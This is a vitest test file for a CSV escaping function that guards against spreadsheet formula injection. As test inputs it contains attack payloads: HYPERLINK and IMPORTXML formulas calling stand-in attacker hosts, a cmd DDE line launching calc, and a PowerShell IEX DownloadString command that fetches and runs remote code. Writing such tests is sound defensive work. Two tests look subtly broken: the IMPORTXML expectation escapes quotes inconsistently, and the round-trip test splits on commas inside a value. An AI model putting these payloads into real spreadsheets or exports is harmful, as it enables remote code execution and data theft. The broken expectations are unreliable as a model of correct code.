import { describe, expect, it } from 'vitest';
import { escapeCsvValue } from '../src/csv.js';

describe('escapeCsvValue', () => {
  describe('formula injection protection', () => {
    it('neutralizes = prefix by prepending apostrophe', () => {
      const result = escapeCsvValue('=1+1');
      expect(result).toBe("\"'=1+1\"");
    });

    it('neutralizes + prefix by prepending apostrophe', () => {
      const result = escapeCsvValue('+1+1');
      expect(result).toBe("\"'+1+1\"");
    });

    it('neutralizes - prefix by prepending apostrophe', () => {
      const result = escapeCsvValue('-1+1');
      expect(result).toBe("\"'-1+1\"");
    });

    it('neutralizes @ prefix by prepending apostrophe', () => {
      const result = escapeCsvValue('@SUM(A1:A10)');
      expect(result).toBe("\"'@SUM(A1:A10)\"");
    });

    it('neutralizes =HYPERLINK formula', () => {
      const result = escapeCsvValue('=HYPERLINK("http://evil","click")');
      expect(result).toBe("\"'=HYPERLINK(\"\"http://evil\"\",\"\"click\"\")\"");
    });

    it('neutralizes cmd formula injection', () => {
      const result = escapeCsvValue("=cmd|'/c calc'!A0");
      expect(result).toBe("\"'=cmd|'/c calc'!A0\"");
    });
  });

  describe('embedded quotes', () => {
    it('escapes embedded double quotes by doubling', () => {
      const result = escapeCsvValue('value with "quotes"');
      expect(result).toBe('"value with ""quotes"""');
    });

    it('escapes multiple embedded quotes', () => {
      const result = escapeCsvValue('a "b" "c" d');
      expect(result).toBe('"a ""b"" ""c"" d"');
    });

    it('escapes single double quote', () => {
      const result = escapeCsvValue('value"with"quotes');
      expect(result).toBe('"value""with""quotes"');
    });
  });

  describe('commas and newlines', () => {
    it('handles commas in values', () => {
      const result = escapeCsvValue('value, with, commas');
      expect(result).toBe('"value, with, commas"');
    });

    it('handles newlines in values', () => {
      const result = escapeCsvValue('line1\nline2\nline3');
      expect(result).toBe('"line1\nline2\nline3"');
    });

    it('handles carriage returns', () => {
      const result = escapeCsvValue('line1\r\nline2');
      expect(result).toBe('"line1\r\nline2"');
    });

    it('handles mixed special characters', () => {
      const result = escapeCsvValue('value, with "quotes" and\nnewlines');
      expect(result).toBe('"value, with ""quotes"" and\nnewlines"');
    });
  });

  describe('combined injection and special characters', () => {
    it('combines formula injection protection with quote escaping', () => {
      const result = escapeCsvValue('=SUM("range")');
      expect(result).toBe("\"'=SUM(\"\"range\"\")\"");
    });

    it('combines formula injection with commas and newlines', () => {
      const result = escapeCsvValue('=cmd, with "quotes"\nand newline');
      expect(result).toBe("\"'=cmd, with \"\"quotes\"\"\nand newline\"");
    });
  });

  describe('edge cases', () => {
    it('handles empty string', () => {
      const result = escapeCsvValue('');
      expect(result).toBe('""');
    });

    it('handles only spaces', () => {
      const result = escapeCsvValue('   ');
      expect(result).toBe('"   "');
    });

    it('handles undefined as empty string', () => {
      const result = escapeCsvValue(undefined);
      expect(result).toBe('""');
    });

    it('handles null as empty string', () => {
      const result = escapeCsvValue(null);
      expect(result).toBe('""');
    });

    it('handles number type', () => {
      const result = escapeCsvValue(42);
      expect(result).toBe('"42"');
    });

    it('handles boolean type', () => {
      const result = escapeCsvValue(true);
      expect(result).toBe('"true"');
    });

    it('does not modify formulas in the middle of a value', () => {
      const result = escapeCsvValue('value =SUM() not at start');
      expect(result).toBe('"value =SUM() not at start"');
    });

    it('does not modify + in the middle of a value', () => {
      const result = escapeCsvValue('value +1 not at start');
      expect(result).toBe('"value +1 not at start"');
    });

    it('handles single quote (apostrophe) in input', () => {
      const result = escapeCsvValue("it's a value");
      expect(result).toBe("\"it's a value\"");
    });
  });

  describe('real-world scenarios', () => {
    it('handles purpose field with injection attempt', () => {
      // Simulates a user entering a malicious purpose
      const result = escapeCsvValue('=IMPORTXML("http://attacker.com","//*[@id]")');
      expect(result).toBe(
        "\"'=IMPORTXML(\"\"http://attacker.com\"\",\"//*[@id]\")\"",
      );
    });

    it('handles recipient field with formula', () => {
      const result = escapeCsvValue('=cmd|"/c powershell IEX(New-Object Net.WebClient).DownloadString(\'http://attacker\')"!A0');
      expect(result).toMatch(/^"'=cmd/);
    });

    it('handles organization field with legitimate special characters', () => {
      const result = escapeCsvValue('Org, Inc. "Official"');
      expect(result).toBe('"Org, Inc. ""Official"""');
    });

    it('round-trips properly in CSV format', () => {
      const values = [
        'normal value',
        '=INJECT',
        '+INJECT',
        'value "with" quotes',
        'value, with, commas',
        'value\nwith\nnewlines',
      ];
      const csvLine = values.map(escapeCsvValue).join(',');
      // Verify all values are quoted and separated by commas
      expect(csvLine.split(',').length).toBe(values.length);
      expect(csvLine).toContain('"');
    });
  });
});
